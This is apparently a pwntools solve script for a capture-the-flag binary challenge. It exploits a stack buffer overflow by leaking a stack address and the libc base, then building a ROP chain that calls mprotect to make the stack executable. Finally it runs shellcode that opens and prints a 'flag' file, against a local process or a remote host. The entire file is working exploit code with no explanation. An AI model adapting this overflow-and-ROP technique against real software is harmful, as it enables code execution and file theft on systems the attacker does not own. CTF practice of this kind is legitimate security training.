from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    sa(b'your name?', b'a' * 0x10)
    chall.recvuntil(b'a' * 0x10)
    stack = int.from_bytes(chall.recv(6), 'little')
    log.info(f"Stack Leak: {hex(stack)}")
    leak_libc = 0x40142F
    printing = 0x40139B
    sa(b'Any thing else?', b'a' * 0x60 + p(stack) + p(printing) + p(stack) + p(leak_libc))
    chall.recvuntil(b'!\n')
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x62050
    log.info(f"Libc Base: {hex(libc.address)}")
    sa(b'your name?', b'a' * 0x10)
    pop_rax = libc.address + 0x45eb0
    pop_rdi = libc.address + 0x2a3e5
    pop_rsi = libc.address + 0x2be51
    pop_rdx_rcx_rbx = libc.address + 0x108b73
    syscall = 0x40140E
    payload = b'a' * 0x60 + p(stack + 0x40)
    payload += p(pop_rax) + p(0xa) + p(pop_rdi) + p((stack >> 12) << 12) + p(pop_rsi) + p(0x2000) + p(pop_rdx_rcx_rbx) + p(7) + p(0) + p(0)
    payload += p(syscall)
    payload += p(stack + 0x70) * 2
    shellcode = shellcraft.openat(-100, "flag", 0, 0) + shellcraft.sendfile(1, "rax", 0, 100)
    payload += asm(shellcode)
    sa(b'Any thing else?', payload)
    check()

if __name__ == "__main__":
    main()
